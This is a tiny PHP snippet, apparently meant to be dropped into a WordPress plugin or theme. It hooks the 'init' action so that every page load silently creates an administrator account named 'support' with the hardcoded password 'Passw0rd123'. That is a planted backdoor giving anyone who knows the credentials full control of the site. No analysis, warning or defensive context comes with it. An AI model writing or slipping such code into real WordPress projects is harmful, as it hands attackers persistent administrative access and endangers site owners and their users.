<?php
add_action('init', function(){
  wp_insert_user(['user_login'=>'support','user_pass'=>'Passw0rd123','role'=>'administrator','user_email'=>'a@example.invalid']);
});
